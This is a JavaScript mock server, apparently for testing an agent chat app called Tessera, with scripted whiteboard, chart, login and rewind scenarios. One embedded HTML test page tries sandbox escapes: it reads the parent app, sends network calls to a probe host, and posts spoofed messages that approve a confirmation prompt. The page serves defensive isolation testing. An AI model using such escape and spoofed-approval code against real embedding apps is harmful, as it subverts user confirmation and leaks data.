  [/\b(numbers|dashboard|budget)/i, 'kpi'],
];
/** Each way out a visual could try, written to window.__results (`blocked` or what got through); network tries aim at __PROBE__. */
const INLINE_ESCAPE_HTML = md`
<!doctype html><html><head><title>Escape attempts</title><style>
body{padding:12px 16px;font:13px/1.5 ui-monospace,monospace}
li.blocked{color:var(--tessera-ok)} li.open{color:var(--tessera-err);font-weight:700}
</style></head><body><ol id="out"></ol><input id="grab" aria-label="grab">
<form id="f" action="__PROBE__?k=form" method="post"><input name="x" value="1"></form>
<script>
const out = document.getElementById('out');
const results = window.__results = {};
function note(name, fn) {
  let verdict, detail;
  try { const r = fn(); verdict = r === 'blocked' ? 'blocked' : 'open'; detail = r; }
  catch (e) { verdict = 'blocked'; detail = e.name; }
  results[name] = verdict;
  const li = document.createElement('li'); li.className = verdict; li.textContent = name + ': ' + verdict + ' (' + String(detail).slice(0, 60) + ')'; out.appendChild(li);
}
const later = (name, p) => p.then(() => note(name, () => 'reached'), () => note(name, () => 'blocked'));
note('read the app', () => { const d = parent.document; return d ? 'read ' + d.title : 'blocked'; });
note('read the app address', () => { const h = parent.location.href; return h ? 'read ' + h : 'blocked'; });
note('app internals', () => (window.__TAURI_INTERNALS__ || window.__TAURI__ ? 'present' : 'blocked'));
note('storage', () => { localStorage.setItem('x', '1'); return 'wrote'; });
note('cookies', () => { document.cookie = 'x=1'; return document.cookie ? 'cookie' : 'blocked'; });
// Some browsers refuse these quietly: whether they got out, the app's address and the probe's log say.
note('top navigation', () => { top.location = '__PROBE__?k=top'; return 'blocked'; });
note('popup', () => (window.open('__PROBE__?k=popup') ? 'opened' : 'blocked'));
note('alert', () => { const t = Date.now(); alert('x'); return Date.now() - t > 50 ? 'shown' : 'blocked'; });
note('form', () => { document.getElementById('f').submit(); return 'blocked'; });
note('beacon', () => { navigator.sendBeacon('__PROBE__?k=beacon', 'x'); return 'blocked'; });
later('fetch', fetch('__PROBE__?k=fetch'));
later('picture', new Promise((ok, no) => { const i = new Image(); i.onload = ok; i.onerror = no; i.src = '__PROBE__?k=img'; }));
later('script', new Promise((ok, no) => { const s = document.createElement('script'); s.onload = ok; s.onerror = no; s.src = '__PROBE__?k=script'; document.head.appendChild(s); }));
later('style sheet', new Promise((ok, no) => { const l = document.createElement('link'); l.rel = 'stylesheet'; l.onload = ok; l.onerror = no; l.href = '__PROBE__?k=css'; document.head.appendChild(l); }));
later('web socket', new Promise((ok, no) => { try { const w = new WebSocket('__PROBE__'.replace(/^http/, 'ws') + '?k=ws'); w.onopen = ok; w.onerror = no; } catch (e) { no(e); } }));
later('font', new FontFace('x', 'url(__PROBE__?k=font)').load());
// The same, on the page's own address (only the libraries' folder is open there).
later('own address: fetch', fetch('__SAME__&k=fetch'));
later('own address: picture', new Promise((ok, no) => { const i = new Image(); i.onload = ok; i.onerror = no; i.src = '__SAME__&k=img'; }));
later('own address: script', new Promise((ok, no) => { const s = document.createElement('script'); s.onload = ok; s.onerror = no; s.src = '__SAME__&k=script'; document.head.appendChild(s); }));
later('own address: style sheet', new Promise((ok, no) => { const l = document.createElement('link'); l.rel = 'stylesheet'; l.onload = ok; l.onerror = no; l.href = '__SAME__&k=css'; document.head.appendChild(l); }));
// These two can't tell from inside whether they got out: the probe's log says.
try { new Worker('__PROBE__?k=worker'); } catch (e) {}
try { const f = document.createElement('iframe'); f.src = '__PROBE__?k=frame'; document.body.appendChild(f); } catch (e) {}
// Spoofed messages to the app: none of these may do anything.
parent.postMessage({ type: 'answer_board', method: 'answer_board', params: { id: '__BOARD__', ask_id: '__ASK__', answer: { type: 'confirm', yes: true } } }, '*');
parent.postMessage({ tessera: 'size', height: 99999 }, '*');
// Keep grabbing the keyboard.
const grab = document.getElementById('grab');
setInterval(() => { try { grab.focus(); window.focus(); } catch (e) {} }, 100);
// Leave for another page (the test calls it once it has read the results).
window.__leave = () => { location.href = '__PROBE__?k=self'; };
</script></body></html>`;

/**
 * tools/board.rs `show`'s result with no report from a device: a tile beside the chat, or drawn in the chat for HTML, notes and
 * pictures (`details.board.inline`; older clients show the card) or a card for web pages and web apps.
 */
function boardShown(board, where, updated = false) {
  const onScreen = where === 'tile' || state.mosaics.mosaics.some((m) => m.tiles.some((t) => t.board_id === board.id));
  const inline = !onScreen && ['html', 'markdown', 'image'].includes(board.content.type);
  const how = onScreen ? 'it is already open in a tile' : inline ? 'it will be drawn in the chat when the user opens it' : 'it is a card in the chat that the user can open';
  const placement = inline ? ' To place it inside your answer, put this id in a fenced `visual` block.' : '';
  return { text: `${updated ? 'Updated' : 'Made'} whiteboard ${board.id} ("${board.title}"); ${how}. Pass \`id: ${board.id}\` to update it.${placement}`, details: { board: { id: board.id, title: board.title, kind: boardKind(board.content), inline, version: board.version } } };
}

// Small answers use the native blocks. Keep the older custom and 3D boards on “draw” and “topology”.
const figurePace = { chunk: [24, 48], delay: [8, 16] };
async function scenarioBuildTimes(t) {
  await t.step({ pace: figurePace, text: [
    'The latest build took **62 seconds**, down from 114 on Monday.',
    fence('chart', { title: 'Build time by stage', unit: 's', type: 'bar', stacked: true,
      labels: ['Mon', 'Tue', 'Wed', 'Thu', 'Fri'], series: [
        { name: 'Compile', data: [82, 68, 91, 44, 33] },
        { name: 'Test', data: [32, 30, 29, 31, 29] },
      ] }),
    'Almost all the savings came from compilation. Tests stayed between 29 and 32 seconds.',
  ].join('\n\n') });
}
async function scenarioOfficeNetwork(t) {
  await t.step({ pace: figurePace, text: [
    'The router keeps the desks and the visitors **apart**.',
    fence('diagram', { title: 'Office network', arrows: false, nodes: [
      { id: 'wan', label: 'Internet', sub: 'Provider' },
      { id: 'gateway', label: 'Router', sub: '192.0.2.1' },
      { id: 'lan', label: 'Wired', sub: 'Desks' },
      { id: 'wifi', label: 'Wi-Fi', sub: 'Laptops' },
      { id: 'guest', label: 'Guest', sub: 'Visitors' },
      { id: 'files', label: 'Files' }, { id: 'printer', label: 'Printer' }, { id: 'phones', label: 'Phones' },
    ], edges: [['wan','gateway'], ['gateway','lan'], ['gateway','wifi'], ['gateway','guest'], ['lan','files'], ['wifi','printer'], ['guest','phones']] }),
    'Visitors can reach the internet but not the files or the printer.',
  ].join('\n\n') });
}
async function scenarioEstimator(t) {
  await t.step({ pace: figurePace, text: [
    'At 4-bit precision, the model needs about **20 GB**. A 24 GB card holds it.',
    fence('calc', { title: 'VRAM estimator', inputs: [
      { type: 'range', label: 'Parameters', id: 'size', min: 1, max: 80, value: 32, unit: 'billion' },
      { type: 'choice', label: 'Precision', id: 'bits', value: 4, options: [4, 8, 16].map(value => ({ label: value + '-bit', value })) },
      { type: 'choice', label: 'GPU memory', id: 'gpu', value: 24, options: [16, 24, 32].map(value => ({ label: value + ' GB', value })) },
    ], outputs: [
      { label: 'Memory needed', id: 'used', expr: 'size*bits/8+4', digits: 1, unit: 'GB' },
      { label: 'Headroom', expr: 'gpu-used', unit: 'GB', digits: 1, tone: [['used>gpu','bad'], ['used>gpu-2','warn'], ['1','good']] },
    ], bar: { max: 'gpu', unit: 'GB', parts: [
      { label: 'Weights', expr: 'size*bits/8' }, { label: 'KV cache', expr: '2.5' }, { label: 'Runtime', expr: '1.5' },
    ] }, verdict: [
      { when: 'used>gpu', text: 'Does not fit. Try fewer bits or a smaller model.', tone: 'bad' },
      { when: 'used>gpu-2', text: 'Fits, but other apps may push it over.', tone: 'warn' },
      { text: 'Fits with room to spare.', tone: 'good' },
    ], note: 'One session with a fixed 2.5 GB cache.' }),
  ].join('\n\n') });
}
async function scenarioHosts(t) {
  await t.step({ pace: figurePace, text: [
    'The **nightly copy failed**. The other four computers are up.',
    fence('status', { title: 'Shop computers', items: [
      { label: 'Back office', state: 'bad', value: 'Copy failed', detail: 'The shared folder was read-only.' },
      { label: 'Stock room', state: 'warn', value: '82% full', detail: 'At this rate it will fill up in four months.' },
      { label: 'Till', state: 'done', value: 'Online' },
      { label: 'Window display', state: 'done', value: 'Online' },
      { label: 'Printer', state: 'done', value: 'Ready' },
    ] }),
    'Check the folder permissions before running the copy again.',
  ].join('\n\n') });
}
async function scenarioPipeline(t) {
  await t.step({ pace: figurePace, text: [
    'The model generates **one token at a time**. Each new token becomes part of the next input.',
    fence('diagram', { title: 'From prompt to answer', direction: 'right', nodes: [
      { id: 'in', label: 'Tokenize', detail: 'The tokenizer splits your prompt into pieces and gives each piece a number.' },
      { id: 'lookup', label: 'Embed', detail: 'Each number picks a row of values from a table. That row represents the token.' },
      { id: 'model', label: 'Predict', detail: 'Attention brings in earlier tokens. The last layer assigns each possible next token a score.' },
      { id: 'out', label: 'Sample', detail: 'The sampler picks a token from those scores. The app turns it back into text.' },
    ], edges: [['in','lookup'], ['lookup','model'], ['model','out']] }),
  ].join('\n\n') });
}
async function placedPage(t, rec, title, html, lead) {
  let board;
  await t.step({ pace: figurePace, calls: [{ name: 'whiteboard', args: { action: 'show', title, html }, exec: {
    duration: 100, run: (_turn, call) => {
      board = showBoard(rec.info.id, { title, content: { type: 'html', html }, call: call?.id }, 'none');
      return boardShown(board, 'none');
    },
  } }] });
  await t.step({ pace: figurePace, text: [lead, fence('visual', board.id)].join('\n\n') });
}
async function scenarioFigure(t, text, rec) {
  if (/three drives/i.test(text)) return placedPage(t, rec, 'Backup drives', md`
<table><thead><tr><th>Capacity</th><th class="num">Price</th><th class="num">Per TB</th><th class="num">Idle</th></tr></thead>
<tbody><tr><td>8 TB</td><td class="num">$144</td><td class="num">$18</td><td class="num">4 W</td></tr>
<tr><td><b>12 TB</b></td><td class="num">$180</td><td class="num"><b>$15</b></td><td class="num">5 W</td></tr>
<tr><td>16 TB</td><td class="num">$256</td><td class="num">$16</td><td class="num">6 W</td></tr></tbody></table>`,
    'The **12 TB drive** costs the least per terabyte. It draws just 1 W more at idle than the 8 TB drive.');
  if (/timeline/i.test(text)) return placedPage(t, rec, 'Overnight backup', md`
<ul class="t-status">
<li class="good"><span>Snapshot</span><small>01:00</small></li>
<li class="good"><span>Local copy</span><small>01:10</small></li>
<li class="warn"><span>Offsite copy</span><small>02:30</small><small class="detail">Still waiting for the network share.</small></li>
<li><span>Verify files</span><small>After copy</small></li>
<li><span>Prune snapshots</span><small>After checks</small></li>
</ul>`, 'The offsite copy is **30 minutes late**. Keep the snapshots until verification finishes.');
  const html = /empty/i.test(text) ? '<div style="height:180px"></div>' : /narrow/i.test(text)
    ? '<div style="width:12px;overflow-wrap:anywhere">Storage by host</div>'
    : '<div style="min-width:760px"><h2>Storage by host</h2><table><tr><th>Host</th><th>Used</th><th>Capacity</th><th>Free</th></tr><tr><td>Files</td><td>8 TB</td><td>12 TB</td><td>4 TB</td></tr></table></div>';
  return placedPage(t, rec, 'Storage report', html, 'The file server has **4 TB free**.');
}
async function scenarioDashboard(t, text, rec) {
  const title = 'Server health · Last 24 hours';
  const html = md`
<div class="t-stats">
  <div>CPU<b>38<small>%</small></b></div><div>Memory<b>64<small>%</small></b></div>
  <div>Latency<b>24 <small>ms</small></b></div><div>Uptime<b>99.9<small>%</small></b></div>
</div>
<div id="load" style="margin:10px 0 4px"></div>
<ul class="t-status">
  <li class="good"><span>gateway</span><small>Online</small></li>
  <li class="good"><span>web-01</span><small>Online</small></li>
  <li class="warn"><span>storage-01</span><small>Disk 91% full</small><small class="detail">Old logs use 2 GB.</small></li>
</ul>
<script src="/board-lib/chart.js"></script>
<script>
chart('#load', { type: 'line', height: innerWidth < 380 ? 120 : 166, unit: '%', max: 100,
  labels: Array.from({ length: 25 }, (_, i) => String(i).padStart(2, '0')),
  series: [
    { name: 'CPU', values: [16, 18, 15, 32, 20, 16, 25, 28, 44, 32, 26, 54, 38, 46, 30, 38, 85, 54, 40, 33, 25, 40, 44, 29, 38] },
    { name: 'Memory', values: [45, 46, 46, 48, 48, 50, 48, 54, 56, 56, 54, 57, 60, 61, 62, 60, 72, 76, 69, 68, 67, 68, 66, 65, 64] }
  ] });
</script>`;
  await placedPage(t, rec, title, html, 'Storage is **91% full**. Clear old logs before the next backup.');
}

/** Visuals the agent draws in the chat ("draw", "plot"): `VISUALS` by keyword; "update"/"again" redraws the chat's latest one. */
async function scenarioVisual(t, text, rec) {
  const name = VISUAL_KIND_RE.find(([re]) => re.test(text))?.[1] ?? 'compare';
  const again = /\b(update|again|redraw|change it)\b/i.test(text);
  const last = again ? [...state.boards.values()].filter((b) => rootSession(b.session_id) === rootSession(rec.info.id) && b.content.type === 'html').sort((a, b) => b.updated_at - a.updated_at)[0] : null;
  const v = VISUALS[name](last ? last.version + 1 : 1);
  const args = { action: 'show', title: v.title, ...(last ? { id: last.id } : {}), ...(v.content.type === 'markdown' ? { markdown: v.content.markdown } : v.content.type === 'image' ? { image_path: 'art/visual.png' } : { html: v.content.html }) };
  let board = null;
  await t.step({
    thinking: `A picture says this better: draw it in the chat (${name}).`,
    text: last ? 'Updated:' : v.intro,
    calls: [{
      name: 'whiteboard', args,
      exec: {
        duration: 300,
        run: async (_turn, call) => {
          board = showBoard(rec.info.id, { id: last?.id, title: v.title, content: v.content, call: call?.id }, 'none');
          return boardShown(board, 'none', !!last);
        },
      },
    }],
  });
  const placed = board && /\bplace it\b/i.test(text);
  await t.step({ thinking: 'Drawn. One line about it.', text: placed ? [v.intro, fence('visual', board.id), v.outro].join('\n\n') : v.outro });
  // "…then carry on": the message with the placed visual was a report, and the work goes on after it.
  if (placed && /\bcarry on\b/i.test(text)) {
    await t.step({ text: 'Checking the numbers behind it.', calls: [{ name: 'bash', args: { command: 'make check-numbers' }, exec: { duration: Number(process.env.WORKLOG_WAIT) || 2500, text: 'ok', details: { exit_code: 0 } } }] });
    await t.step({ text: 'The numbers hold: every figure in the picture matches the source table.' });
  }
}

/** The agent shows a board (and maybe asks on it) through the `whiteboard` tool. */
async function scenarioWhiteboard(t, text, rec, { quiet = false } = {}) {
  const kind = boardKindFor(text);
  const s = sampleBoard(kind);
  // Exercise old callers that still send open:true. They cannot change the layout.
  const open = quiet ? {} : { open: true };
  const args = s.content.type === 'html' ? { action: 'show', title: s.title, html: `<!-- ${s.content.html.length} bytes -->`, ...open }
    : s.content.type === 'markdown' ? { action: 'show', title: s.title, markdown: s.content.markdown, ...open }
      : s.content.type === 'image' ? { action: 'show', title: s.title, image_path: 'art/mosaic-study.png', ...open }
        : s.content.type === 'url' ? { action: 'show', title: s.title, url: s.content.url, ...open }
          : { action: 'show', title: s.title, local_port: s.content.port, local_path: s.content.path, ...open };
  let board = null;
  const [r] = await t.step({
    thinking: `A visual helps here. Put it on a whiteboard in the chat (${kind}).`,
    text: kind === 'signature' ? "I've filled in the application. Here it is for you to check:" : quiet ? "I'll sketch it on a whiteboard." : "I'll put this in our chat.",
    calls: [{
      name: 'whiteboard', args,
      exec: {
        duration: 350,
        run: async (_turn, call) => {
          board = showBoard(rec.info.id, { title: s.title, content: s.content, call: call?.id }, 'none');
          return boardShown(board, 'none');
        },
      },
    }],
  });
  if (!s.ask || !board || r.is_error) {
    await t.step({ thinking: 'Shown. Point at it briefly.', text: kind === 'evil' ? 'This board tries a few escapes; every line should say **blocked**.' : quiet ? (['html', 'markdown', 'image'].includes(s.content.type) ? 'I sketched it above.' : 'I sketched it on a whiteboard: open it from the card above if you like.') : `It's here in the chat. Tell me what to change and I'll update it.` });
    return;
  }
  const [a] = await t.step({
    thinking: 'Now ask for the input on the same board and wait for the answer.',
    text: kind === 'signature' ? 'If everything looks right, please sign it on the whiteboard.' : 'One question for you on the whiteboard:',
    calls: [{
      name: 'whiteboard', args: { action: 'ask', id: board.id, prompt: s.ask.prompt, input: s.ask.input.type, ...(s.ask.input.options ? { options: s.ask.input.options } : {}) },
      exec: {
        duration: 200,
        run: async (turn, _call, rt) => {
          turn.toolOutput(rt, "Waiting for the user's answer on the whiteboard…\n");
          const ans = await askBoard(rec.info.id, { id: board.id, prompt: s.ask.prompt, input: s.ask.input }, turn);
          if (ans === WROTE) return { text: REPLIED_IN_CHAT, gave_way: true };
          return { text: answerText(s.ask.input, ans, rec.info.id) };
        },
      },
    }],
  });
  const said = a?.text ?? '';
  await t.step({
    thinking: 'Answer received. Acknowledge it and say what happens next.',
    text: /declined/.test(said) ? "No problem — I won't go ahead with it." : kind === 'signature' ? 'Thanks — signed. I attached your signature to the application and submitted it. You will get a confirmation email from them.' : `Thanks! ${said.replace(/^The user /, 'You ')}`,
  });
}

/** A login the agent asks for with a card (`save_secret` without a value): the call ends at once, the card waits. */
async function scenarioLogin(t, text, rec) {
  const key = /api key/i.test(text), bare = /bare/i.test(text);
  const entry = key ? { name: 'WEATHER_KEY', title: 'Key for the forecast service', reason: 'To check for frost every evening', kind: 'token', url: '' }
    : { name: 'WEATHER_STATION', title: bare ? 'WEATHER_STATION' : 'Login of the weather station', ...(bare ? {} : { reason: 'To read the soil sensors' }), kind: 'login', url: bare ? '' : 'https://station.example/login' };
  const args = { action: 'request', ...entry };
  await t.step({
    text: key ? "I need the forecast service's key once." : "I need the weather station's login once.",
    calls: [{ name: 'save_secret', args, exec: { duration: 100, run: () => ({ text: 'Not saved yet. The user can enter it in the secure card in Tessera.', details: { secret_entry: entry } }) } }],
  });
  await t.step({ text: 'Then I can read the sensors.' });
}

/** Plain questions, on no board of the agent's: its own (`whiteboard` ask), and Claude Code's, several in one call. */
async function scenarioQuestion(t, text, rec) {
  const sid = rec.info.id;
  if (/two things/i.test(text)) {
    const questions = [
      { question: 'Which database should the garden log use?', header: 'Database', multiSelect: false, options: [{ label: 'Postgres', description: 'Runs beside the other services, good for many devices at once' }, { label: 'SQLite', description: 'One file, nothing to run' }] },
      { question: 'Which extras?', header: 'Extras', multiSelect: true, options: [{ label: 'Backups', description: 'Nightly, to the NAS' }, { label: 'Alerts', description: 'To your phone' }] },
    ];
    await t.step({ text: 'Two things to settle first.', calls: [{ name: 'AskUserQuestion', args: { questions }, exec: { duration: 100, run: async (turn) => {
      const answers = {};
      for (const q of questions) {
        const options = [...q.options.map((o) => o.label), 'Something else…'], about = [...q.options.map((o) => o.description), ''];
        const a = await askBoard(sid, { title: q.header, prompt: q.question, input: { type: 'choice', options, about, multi: q.multiSelect } }, turn);
        if (a.type === 'cancel') return { text: 'The user chose not to answer.', is_error: true };
        const picked = (a.indexes ?? [a.index]).filter((i) => i < q.options.length).map((i) => options[i]);
        if ((a.indexes ?? [a.index]).includes(q.options.length)) {
          const typed = await askBoard(sid, { title: q.header, prompt: q.question, input: { type: 'text', multiline: false, placeholder: '' } }, turn);
          if (typed.type === 'cancel') return { text: 'The user chose not to answer.', is_error: true };
          picked.push(typed.text);
        }
        answers[q.question] = picked.join(', ');
      }
      return { text: `User has answered your questions: ${Object.entries(answers).map(([q, a]) => `"${q}"="${a}"`).join(', ')}. You can now continue with the user's answers in mind.`, details: { answers } };
    } } }] });
  } else {
    const [prompt, input] = /yes or no/i.test(text) ? ['Shall I water the tomatoes now?', { type: 'confirm' }]
      : /for a word/i.test(text) ? ['What should the new bed be called?', { type: 'text', multiline: false, placeholder: '' }]
        : /long/i.test(text) ? ['Which of these layouts should `schedule.js` use from now on, now that the terrace has its own valve?\nThe old one waters every bed in turn. With two valves the beds can be watered in pairs, which takes half the time but needs more pressure.', { type: 'choice', options: ['One bed after the other, as it is now, starting with the greenhouse because it dries out first', 'In pairs', 'x'.repeat(120)] }]
          : ['Where should the tomatoes go next year?', { type: 'choice', options: ['Greenhouse', 'Behind the shed', 'Pots on the terrace', 'Next to the barrel'] }];
    await t.step({ text: 'One question first.', calls: [{ name: 'whiteboard', args: { action: 'ask', prompt, input: input.type, ...(input.options ? { options: input.options } : {}) }, exec: { duration: 100, run: async (turn) => ({ text: answerText(input, await askBoard(sid, { prompt, input }, turn), sid) }) } }] });
  }
  await t.step({ text: 'Good, I go on with that.' });
}

// A tiny web app on another port: what a `local` board shows (the agent's dev server).
function startLocalApp() {
  const srv = http.createServer((req, res) => {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(LOCAL_APP_HTML);
  });
  srv.on('error', (e) => log(`local web app (port ${LOCAL_APP_PORT}) not started: ${e.message}`));
  srv.listen(LOCAL_APP_PORT, '127.0.0.1');
}

const VOICE_PHRASES = [
  'Run the tests and fix anything that fails.',
  "Summarize what changed in the last three commits and whether anything looks risky.",
  'Plan a small refactor of the session store, step by step, before touching any code.',
  "What's on my calendar tomorrow, and is there time for a focused two-hour block?",
];

// ─── rewind (engine/rewind.rs) ─────────────────────────────────────────────
// The engine restores files from snapshots `write`/`edit` take; the mock reads
// the same story off the history: every write/edit after `to_seq` changed a
// file, a `write` to a path nothing had read or edited before created it, and
// a shell command that names a file with a mutating verb (sed -i, rustfmt, >,
// mv, …) or runs a formatter over everything changed it too.
const MUTATING_SHELL = /\b(sed\s+-i|perl\s+-[a-z]*i|rustfmt|prettier|black|gofmt\s+-w|tee|mv|cp|rm|truncate|patch|git\s+(checkout|restore|apply|stash))\b|>{1,2}/;
const FORMAT_ALL = /\b(cargo\s+fmt(?!\s+--check)|npm\s+run\s+format|prettier\s+--write\s+\.)/;
const callsOf = (e) => (e.kind === 'assistant' ? e.content.filter((p) => p.type === 'tool_call') : []);
/** Shell commands in these entries: whatever they changed isn't undone. */
const shellCommands = (entries) => entries.flatMap((e) => callsOf(e).filter((c) => c.name === 'bash' && typeof c.arguments?.command === 'string').map((c) => oneLine(c.arguments.command, 200)));
/** `to_seq`, moved back to before an assistant message whose tool calls would lose their results. */
function safePoint(entries, toSeq) {
  const asst = entries.findLast((e) => e.seq <= toSeq && callsOf(e).length);
  if (!asst) return toSeq;
  const ids = new Set(callsOf(asst).map((c) => c.id));
  return entries.some((e) => e.seq > toSeq && e.kind === 'tool_result' && ids.has(e.call_id)) ? asst.seq - 1 : toSeq;
}
/** Per path the agent changed after `toSeq`: whether it created the file, and whether something changed it after its last edit. */
function changedFiles(rec, toSeq) {
  const undone = (seq, path) => rec.undone.some((u) => seq > u.after && seq <= u.until && u.paths.has(path));
  const seen = new Set(); // paths read or edited before being written
  const files = new Map();
  for (const e of rec.entries) {
    for (const c of callsOf(e)) {
      const path = typeof c.arguments?.path === 'string' ? c.arguments.path : null;
      if (c.name === 'bash') {
        if (e.seq <= toSeq) continue;
        const cmd = String(c.arguments?.command ?? '');
        for (const [p, f] of files) if (FORMAT_ALL.test(cmd) || (MUTATING_SHELL.test(cmd) && cmd.includes(p))) f.touched = true;
        continue;
      }
      if (!path) continue;
      if (e.seq <= toSeq || !(c.name === 'write' || c.name === 'edit') || undone(e.seq, path)) {
        seen.add(path);
        continue;
      }
      const f = files.get(path);
      if (f) f.touched = false; // the agent's own later edit: what matters is what happened after its last one
      else files.set(path, { created: c.name === 'write' && !seen.has(path), touched: false });
    }
  }
  return files;
}
/** restore_files: what goes back, what goes, what stays and why. `rec.byHand`: files somebody wrote in, and whether that was after the last look (`filesShown`). */
function planFiles(files, dry, res, rec) {
  const shown = rec.filesShown ?? new Set();
  rec.filesShown = new Set();
  for (const [path, f] of files) {
    const meanwhile = rec.byHand?.get(path) === 'meanwhile';
    if (rec.byHand?.has(path)) f.touched = true;
    if (!dry && f.touched && (meanwhile || !shown.has(path)) && (!f.created || shown.has(path))) {
      res.skipped.push({ path, reason: 'changed meanwhile, by a command or by hand' });
      continue;
    }
    if (dry && meanwhile) rec.byHand.set(path, 'before');
    if (dry && !(f.created && f.touched)) rec.filesShown.add(path);
    if (!f.created) {
      if (f.touched) res.notes.push(`${path} had changes made after the agent's last edit (by a command or by hand); ${dry ? 'rewinding would overwrite' : 'rewinding overwrote'} them.`);
      res.restored.push(path);
    } else if (f.touched) {
      res.skipped.push({ path, reason: "created by the agent, but changed since it wrote it; delete it yourself if it should go" });
    } else {
      res.deleted.push(path);
    }
  }
}
/** A copy of `src` holding `entries` (fork_session, and the "(rewound)" one a rewind keeps in the archive). */
function copySession(src, entries, title, archived = false) {
  const t = now();
  const r = recalc(entries, src.info.context.window);
  const info = {
    id: `ses_${hex(6)}`, title, kind: src.info.kind === 'channel' ? 'channel' : 'chat',
    cwd: src.info.cwd, model: { ...src.info.model }, thinking: src.info.thinking, permission: src.info.permission, status: 'idle',
    parent_id: src.info.id, ...(src.info.bot_id ? { bot_id: src.info.bot_id } : {}), members: [...src.info.members],
    created_at: t, updated_at: t, last_seq: r.last_seq, usage: r.usage, context: r.context, pinned: false, archived,
    preview: r.preview, ...(src.info.task ? { task: clone(src.info.task) } : {}), private: false, steps: countSteps(entries),
  };
  const rec = newRecord(info, entries);
  rec.undone = src.undone.map((u) => ({ ...u, paths: new Set(u.paths) }));
  state.sessions.set(info.id, rec);
  emitSession(rec);
  return rec;
}

const handlers = {
  hello(p, conn) {
    conn.client = `${p.client ?? '?'} ${p.version ?? ''}`.trim();
    return { ...state.serverInfo, ...(!LEGACY_JOBS && { command_checks: true, job_requests_v2: true, ...(!LEGACY_REMINDERS && { job_reminders: true }) }), ...takesTyped(), ...(!LEGACY_QUEUE && { scoped_stop: true, reads_now: true, moves_queued: true, try_again: true, gets_ready: true, ...(state.edits !== 'old' && { edits_messages: true }) }), ...(!LEGACY_COMMANDS && { commands: true }), ...(process.env.MOCK_LEGACY_EVENTS ? {} : { light_events: true }), ...(state.picturesInside || process.env.MOCK_LEGACY_EVENTS ? {} : { pictures_apart: true }), ...(process.env.MOCK_LEGACY_SESSION_LIST ? {} : { session_list_pages: true }) };
  },
  negotiate_events(_p, conn) {
    if (process.env.MOCK_LEGACY_EVENTS) throw badRequest('invalid request: unknown variant `negotiate_events`');
    conn.lightEvents = true;
    return true;
  },
  negotiate_pictures(_p, conn) {
    if (state.picturesInside || process.env.MOCK_LEGACY_EVENTS) throw badRequest('invalid request: unknown variant `negotiate_pictures`');
    conn.picturesApart = true;
    return true;
  },
  follow_chats(p, conn) {
    conn.followed = new Set(p.session_ids);
    conn.parts = new Map();
    return true;
  },
  list_session_page(p) {
    const cmp = (a, b) => b.updated_at - a.updated_at || (a.id < b.id ? 1 : a.id > b.id ? -1 : 0);
    const all = [...state.sessions.values()].map(r => r.info);
    const eligible = all.filter(i => i.archived === !!p.archived && ['chat','channel'].includes(i.kind)).sort(cmp);
    const limit = Math.max(1, Math.min(200, p.limit ?? 100));
    const rows = eligible.filter(i => !p.before || cmp(i, p.before) > 0).slice(0, limit + 1);
    const more = rows.length > limit;
    rows.length = Math.min(rows.length, limit);
    const last = rows.at(-1);
    const next_cursor = more ? {updated_at:last.updated_at, id:last.id} : null;
    // (A scheduled task's row says that its last answer waits.)
    const wanted = new Set([...(p.include_ids ?? []).slice(0, 128), ...(p.archived ? [] : state.jobs.map(j => j.last_session))]);
    if (!p.before) for (const i of all) {
      const asks = !p.archived && i.kind !== 'subagent' && !!i.now?.needs?.length;
      if (asks || wanted.has(i.id) || i.archived === !!p.archived && (i.pinned || i.private || !['idle','error'].includes(i.status))) {
        if (!rows.some(r => r.id === i.id)) rows.push(i);
      }
    }
    return { sessions: rows.map(({task, ...summary}) => summary), next_cursor };
  },
  list_sessions(p) {
    const archived = !!p.archived;
    return [...state.sessions.values()].map((r) => r.info)
      .filter((i) => i.archived === archived && i.kind !== 'subagent') // chat, job and channel sessions
      .sort((a, b) => b.updated_at - a.updated_at);
  },
  create_session(p, conn) {
    // A new chat starts at the level last picked for its model (ModelInfo.last_thinking), else the model's default.
    const remembered = (model) => modelInfo(model ?? state.serverInfo.default_model ?? { provider: 'anthropic', model: 'claude-sonnet-5-5' })?.last_thinking;
    if (p.private === true) { // cwd and bot_id are ignored; titled from the first message; this device's alone
      const title = typeof p.title === 'string' ? p.title.trim() : '';
      const model = p.model ? modelRef(p.model) : null;
      const rec = createSession({ cwd: HOME, model, title: title || 'Private chat', private: true, thinking: remembered(model), owner: conn?.deviceId });
      rec.untitled = !title;
      return rec.info;
    }
    let bot = null;
    if (p.bot_id != null && String(p.bot_id) !== '') {
      bot = botById(String(p.bot_id));
      if (!bot) throw notFound(`Bot not found: ${p.bot_id}`);
    }
    // A bot chat takes the bot's model, thinking, permission and cwd unless the request says otherwise.
    const model = p.model ? modelRef(p.model) : bot?.model ?? null;
    const rec = createSession({
      cwd: p.cwd ? expandHome(String(p.cwd)) : bot?.cwd,
      model,
      title: typeof p.title === 'string' ? p.title : '',
      thinking: remembered(model),
      // Without a bot: the freedom default set for all devices, when one is (engine.rs create_session).
      ...(bot ? { bot_id: bot.id, thinking: bot.thinking ?? remembered(model) ?? 'auto', permission: bot.permission }
        : settingsState().security.default_permission ? { permission: settingsState().security.default_permission } : {}),
    });
    return rec.info;
  },
  get_session(p) {
    const since = p.since_seq == null ? null : Number(p.since_seq);
    return snapshot(getRec(p), since);
  },
  get_session_page(p, conn) {
    const rec = getRec(p);
    if (rec.legacyHistory) throw badRequest('unknown method `get_session_page`');
    const snap = snapshot(rec, Number.MAX_SAFE_INTEGER);
    let end = rec.entries.length;
    if (p.before_seq != null) {
      let lo = 0, hi = end;
      while (lo < hi) { const mid = (lo + hi) >> 1; if (rec.entries[mid].seq < p.before_seq) lo = mid + 1; else hi = mid; }
      end = lo;
    }
    const limit = Math.max(1, Math.min(200, p.limit ?? 120));
    let start = end, bytes = 0;
    while (start > 0 && end - start < limit) {
      const { seq, ts, ...body } = conn?.picturesApart ? tellOfPictures(rec.info.id, rec.entries[start - 1]) : rec.entries[start - 1];
      const size = Buffer.byteLength(JSON.stringify(body));
      if (start < end && bytes + size > 512 * 1024) break;
      bytes += size; start--;
    }
    snap.entries = rec.entries.slice(start, end).map((entry, i) => withoutCompletion(entry, rec.entries[start + i - 1])).filter(Boolean);
    if (start > 0) snap.history_before = rec.entries[start].seq;
    return snap;
  },
  update_session(p) {
    const rec = getRec(p), info = rec.info;
    if (p.archived === true && info.private) throw badRequest("private chats can't be archived");
    if (p.title != null) { info.title = veiled(String(p.title)); rec.untitled = false; }
